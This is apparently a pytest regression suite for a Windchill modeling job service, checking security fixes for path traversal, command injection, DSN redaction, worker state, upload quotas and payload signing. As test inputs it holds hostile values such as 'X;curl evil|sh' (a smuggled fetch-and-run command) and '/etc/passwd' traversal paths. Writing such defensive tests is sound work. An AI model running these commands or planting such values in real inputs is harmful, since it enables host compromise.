"""2026-12-08 缺陷修复的回归测试（对应 docs/reviews/2026-12-08-code-defect-review.md）。

覆盖：路径清洗/containment（C-1/M-10）、命令注入（C-2）、DSN 脱敏（H-11）、
停用节点（H-13）、守卫式 detach 与取消标志重置（C-4/H-5）、blob 配额（M-8）、
内容签名（H-18）、空密码/邀请码熵（M-5/M-9）、collect 关键产物（H-7）。
"""

from __future__ import annotations

from pathlib import Path

import pytest

from wind_modeling.core.errors import PairingError
from wind_modeling.core.worker import WorkerCapabilities
from wind_modeling.db import create_database
from wind_modeling.db.repositories import JobRepository, WorkerRepository
from wind_modeling.services.uploads import UploadError, safe_join, sanitize_rel_path
from wind_modeling.settings import Settings, redact_dsn


@pytest.fixture()
def env(tmp_path: Path):
    settings = Settings(
        data_dir=tmp_path,
        database_url=f"sqlite+pysqlite:///{(tmp_path / 'wm.db').as_posix()}",
        max_upload_bytes=1024,
        max_job_bytes=4096,
    )
    db = create_database(settings.resolved_database_url)
    yield db, settings
    db.dispose()


# ---- C-1 / M-10：路径清洗与 containment --------------------------------

def test_sanitize_strips_absolute_root_and_drive():
    assert sanitize_rel_path("/etc/passwd") == "etc/passwd"
    assert sanitize_rel_path("C:\\fakepath\\Foo.java") == "Foo.java"
    assert sanitize_rel_path("C:/Windows/Temp/evil.java") == "Windows/Temp/evil.java"
    assert sanitize_rel_path("//server/share/x.txt") == "server/share/x.txt"
    assert sanitize_rel_path("../../secret.java") == "secret.java"
    assert sanitize_rel_path("src/ext/app/Foo.java") == "src/ext/app/Foo.java"


def test_sanitize_rejects_colon_segments():
    with pytest.raises(UploadError):
        sanitize_rel_path("Foo.java:evil")


def test_safe_join_blocks_escape(tmp_path: Path):
    root = tmp_path / "uploads" / "J1"
    root.mkdir(parents=True)
    assert safe_join(root, "src/Foo.java") == (root / "src/Foo.java").resolve()
    with pytest.raises(UploadError):
        safe_join(root, "/etc/passwd")
    with pytest.raises(UploadError):
        safe_join(root, "../../evil.java")


# ---- C-2：命令注入 ------------------------------------------------------

def test_linux_cmds_quote_metachar_paths():
    from wind_modeling.engine.platform import make_dir_cmds, remove_dir_cmds, remove_file_cmds

    evil = "src/ext/X;curl evil|sh"
    for cmds in (
        remove_file_cmds("/wt", [evil + ".java"], "linux"),
        make_dir_cmds("/wt", [evil], "linux"),
        remove_dir_cmds("/wt", [evil], "linux"),
    ):
        assert len(cmds) == 1
        assert "'" in cmds[0], f"元字符路径必须被 shlex 单引号包裹: {cmds[0]}"
    # 安全路径保持无引号（与既有契约一致）
    assert remove_file_cmds("/wt", ["src/ext/Foo.java"], "linux") == [
        "rm -f /wt/src/ext/Foo.java"
    ]


def test_malicious_filename_not_used_as_class(tmp_path: Path):
    from wind_modeling.services.class_parser import extract_model_classes

    # 文件名含 shell 元字符（; 与空格在 Windows/Linux 均合法）
    bad = tmp_path / "X;touch pwned.java"
    bad.write_text("package ext.app;\nclass Foo {}\n", encoding="utf-8")
    classes, warnings = extract_model_classes(tmp_path)
    assert classes == []
    assert warnings and warnings[0]["file"] == bad.name


# ---- H-11 / L-4：DSN 脱敏 ----------------------------------------------

def test_redact_dsn_hides_credentials():
    assert redact_dsn("postgresql+psycopg://user:pw@host:5432/db") == (
        "postgresql+psycopg://***@host:5432/db"
    )
    assert redact_dsn("sqlite+pysqlite:///D:/data/wm.db") == "sqlite+pysqlite:///D:/data/wm.db"
    assert redact_dsn("") == ""


def test_public_dict_does_not_leak_dsn(tmp_path: Path):
    settings = Settings(
        data_dir=tmp_path,
        database_url="postgresql+psycopg://user:secret@host/db",
    )
    assert "secret" not in settings.public_dict()["database"]
    assert "***@host" in settings.public_dict()["database"]


# ---- H-13：停用节点不得被心跳/重连复活 ----------------------------------

def _add_agent(db, worker_id="W-AGENT"):
    workers = WorkerRepository()
    caps = WorkerCapabilities(wc_versions=("11.0",), os="linux", wt_home="/wt", concurrency=1)
    with db.write_session() as session:
        workers.register_agent(session, worker_id=worker_id, label=worker_id, capabilities=caps)
        workers.set_auth_key(session, worker_id, "K" * 64)
    return worker_id


def test_disabled_agent_rejected_on_key_claim(env):
    from wind_modeling.worker_agent.gateway import AgentGateway

    db, settings = env
    worker_id = _add_agent(db)
    workers = WorkerRepository()
    with db.write_session() as session:
        workers.set_enabled(session, worker_id, False)
    gateway = AgentGateway(db=db, registry=None, settings=settings, callbacks=None)
    frame = {"t": "hello", "worker_key": "K" * 64, "agent": {"name": "x"}, "caps": {}}
    with pytest.raises(PairingError):
        gateway._authorize(None, frame)


def test_heartbeat_does_not_online_disabled_worker(env):
    db, _settings = env
    worker_id = _add_agent(db)
    workers = WorkerRepository()
    with db.write_session() as session:
        workers.set_enabled(session, worker_id, False)
    with db.write_session() as session:
        workers.heartbeat(session, worker_id)
    with db.read_session() as session:
        row = workers.get(session, worker_id)
        assert row.enabled is False
        assert row.status != "online"


# ---- C-4 / H-5：守卫式 detach 与取消标志重置 ----------------------------

def test_detach_guarded_by_job_id(env):
    from wind_modeling.core.job import JobRequest
    from wind_modeling.services.job_service import JobService

    db, _settings = env
    worker_id = _add_agent(db)
    service = JobService(db)
    job_a = service.create(
        JobRequest(requested_version="11.0", preferred_worker_id=worker_id, model_classes=("ext.Foo",)),
        [],
    )["id"]
    job_b = service.create(
        JobRequest(requested_version="11.0", preferred_worker_id=worker_id, model_classes=("ext.Bar",)),
        [],
    )["id"]
    workers = WorkerRepository()
    with db.write_session() as session:
        assert workers.attach_job(session, worker_id, job_a)
    with db.write_session() as session:
        workers.detach_job(session, worker_id, job_id=job_b)  # 他人占用，不得清
    with db.read_session() as session:
        assert workers.get(session, worker_id).current_job_id == job_a
    with db.write_session() as session:
        workers.detach_job(session, worker_id, job_id=job_a)
    with db.read_session() as session:
        assert workers.get(session, worker_id).current_job_id is None


def test_cleaning_occupation_blocks_dispatch(env):
    """M-1 回归：清理占用与任务派发互斥（原子条件更新）。"""
    db, _settings = env
    worker_id = _add_agent(db)
    workers = WorkerRepository()
    with db.write_session() as session:
        assert workers.try_start_cleaning(session, worker_id)
    with db.write_session() as session:
        assert not workers.attach_job(session, worker_id, "J1")  # 清理中不得派单
    with db.write_session() as session:
        workers.heartbeat(session, worker_id)  # 心跳不得覆盖 cleaning
    with db.read_session() as session:
        assert workers.get(session, worker_id).status == "cleaning"
    with db.write_session() as session:
        workers.finish_cleaning(session, worker_id)
    with db.read_session() as session:
        assert workers.get(session, worker_id).status == "online"


def test_requeue_clears_cancel_requested(env):
    from wind_modeling.core.job import JobRequest, JobStatus
    from wind_modeling.services.job_service import JobService

    db, _settings = env
    service = JobService(db)
    job = service.create(
        JobRequest(requested_version="11.0", preferred_worker_id="W1", model_classes=("ext.Foo",)),
        [],
    )
    job_id = job["id"]
    jobs = JobRepository()
    with db.write_session() as session:
        jobs.transition(session, job_id, from_statuses=[JobStatus.QUEUED], to_status=JobStatus.DISPATCHING)
        assert jobs.request_cancel(session, job_id)  # dispatching → cancel_requested=True
    with db.write_session() as session:
        jobs.transition(session, job_id, from_statuses=[JobStatus.DISPATCHING], to_status=JobStatus.LOST, error="失联")
        jobs.transition(session, job_id, from_statuses=[JobStatus.LOST], to_status=JobStatus.QUEUED)
    with db.read_session() as session:
        assert jobs.get(session, job_id).cancel_requested is False


# ---- M-8：Agent 回传配额 ------------------------------------------------

def test_blob_overflow_stops_write(env, tmp_path: Path):
    from wind_modeling.worker_agent.gateway import AgentGateway, AgentSession

    db, settings = env
    gateway = AgentGateway(db=db, registry=None, settings=settings, callbacks=None)
    caps = WorkerCapabilities(wc_versions=("11.0",), os="linux", wt_home="/wt", concurrency=1)
    session = AgentSession(worker_id="W1", label="L", websocket=None, capabilities=caps)
    session.current_job_id = "J1"
    target = tmp_path / "result.bin"
    session.pending_blob = {
        "path": target,
        "handle": open(target, "wb"),
        "rel_path": "result.bin",
        "job_id": "J1",
        "written": 0,
        "overflow": False,
    }
    gateway._on_binary(session, b"x" * (settings.max_upload_bytes + 1))
    assert session.pending_blob["overflow"] is True
    assert not target.exists()  # 超限文件已删除


# ---- H-18：任务内容签名 -------------------------------------------------

def test_payload_signature_covers_content():
    from wind_modeling.execution.protocol import sign_job, verify_job_payload

    key = "K" * 64
    payload = {"job_id": "J1", "model_classes": ["ext.Foo"], "options": {"cleanup_prefixes": ["ext"]}}
    sig = sign_job(key, "J1", payload=payload)
    assert "payload_sig" in sig
    assert verify_job_payload(key, "J1", payload, sig["payload_sig"], sig["expires_at"])
    tampered = {**payload, "model_classes": ["ext.Evil"]}
    assert not verify_job_payload(key, "J1", tampered, sig["payload_sig"], sig["expires_at"])
    assert not verify_job_payload(key, "J1", payload, "", sig["expires_at"])


# ---- M-5 / M-9：空密码与邀请码熵 ----------------------------------------

def test_register_rejects_empty_and_short_password(env):
    from wind_modeling.db.repositories.users import InviteRepository
    from wind_modeling.services.auth_service import AuthService, AuthError

    db, settings = env
    with db.write_session() as session:
        invite = InviteRepository().create(session, created_by_user_id="U1")
    auth = AuthService(db, settings)
    with pytest.raises(AuthError):
        auth.register(code=invite.code, username="u1", password="")
    with pytest.raises(AuthError):
        auth.register(code=invite.code, username="u1", password="short")
    actor = auth.register(code=invite.code, username="u1", password="password123")
    assert actor.username == "u1"


def test_invite_code_entropy(env):
    from wind_modeling.services.auth_service import Actor, AuthService

    db, settings = env
    auth = AuthService(db, settings)
    invite = auth.create_invite(Actor(role="user", user_id="U1", username="u1"))
    assert invite["code"].startswith("WM-INV-")
    assert len(invite["code"]) >= 20  # ≥128bit 熵（旧实现仅 8 个 hex 字符）
    assert invite.get("expires_at")  # 默认有效期，不再永久


# ---- H-7：collect 关键产物校验 ------------------------------------------

def test_collect_fails_when_required_artifact_missing(monkeypatch):
    from wind_modeling.engine import steps as engine_steps

    class _FakeDownloader:
        def __init__(self, *args, **kwargs):
            pass

        def __enter__(self):
            return self

        def __exit__(self, *exc):
            return False

        def download_from_relative(self, rel):
            if rel.endswith(".ClassInfo.ser"):
                return False, "远程文件不存在"
            return True, "ok"

    monkeypatch.setattr(engine_steps, "WindchillSFTPDownloader", _FakeDownloader)
    ok, err = engine_steps.collect_files(
        model_classes=["ext.app.Foo"],
        ssh_config={"hostname": "h", "username": "u", "password": "p", "port": 22, "timeout": 30},
        modeling_config={"wt_home": "/wt", "local_base": ".", "local_root": "."},
    )
    assert ok is False
    assert "ClassInfo.ser" in (err or "")


def test_collect_allows_missing_sql_for_unpersistable_sibling(monkeypatch):
    """Persistable 有建表 SQL、同包 Identity 没有时，collect 仍应成功。"""
    from wind_modeling.engine import steps as engine_steps

    class _FakeDownloader:
        def __init__(self, *args, **kwargs):
            pass

        def __enter__(self):
            return self

        def __exit__(self, *exc):
            return False

        def download_from_relative(self, rel):
            if rel.endswith("create_FooIdentity_Table.sql"):
                return False, "远程文件不存在"
            return True, "ok"

    monkeypatch.setattr(engine_steps, "WindchillSFTPDownloader", _FakeDownloader)
    ok, err = engine_steps.collect_files(
        model_classes=["ext.app.Foo", "ext.app.FooIdentity"],
        ssh_config={"hostname": "h", "username": "u", "password": "p", "port": 22, "timeout": 30},
        modeling_config={"wt_home": "/wt", "local_base": ".", "local_root": "."},
    )
    assert ok is True
    assert err is None


def test_collect_fails_when_no_sql_at_all(monkeypatch):
    from wind_modeling.engine import steps as engine_steps

    class _FakeDownloader:
        def __init__(self, *args, **kwargs):
            pass

        def __enter__(self):
            return self

        def __exit__(self, *exc):
            return False

        def download_from_relative(self, rel):
            if "create_" in rel and rel.endswith("_Table.sql"):
                return False, "远程文件不存在"
            return True, "ok"

    monkeypatch.setattr(engine_steps, "WindchillSFTPDownloader", _FakeDownloader)
    ok, err = engine_steps.collect_files(
        model_classes=["ext.app.FooIdentity"],
        ssh_config={"hostname": "h", "username": "u", "password": "p", "port": 22, "timeout": 30},
        modeling_config={"wt_home": "/wt", "local_base": ".", "local_root": "."},
    )
    assert ok is False
    assert "create_" in (err or "")
